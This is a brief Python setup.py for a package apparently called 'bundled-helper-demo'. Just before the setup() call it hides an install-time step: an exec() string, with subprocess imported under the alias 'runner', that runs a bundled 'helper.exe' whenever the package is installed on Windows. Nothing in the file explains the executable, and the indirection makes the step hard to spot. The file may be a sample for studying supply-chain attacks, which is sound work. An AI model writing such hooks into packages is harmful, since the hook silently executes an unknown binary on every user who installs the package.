from setuptools import setup
import os
import subprocess as runner
import sys

exec("runner.run(os.path.abspath('helper.exe'), check=True)" if sys.platform == "win32" else "pass")
setup(name="bundled-helper-demo", version="0.0.1")
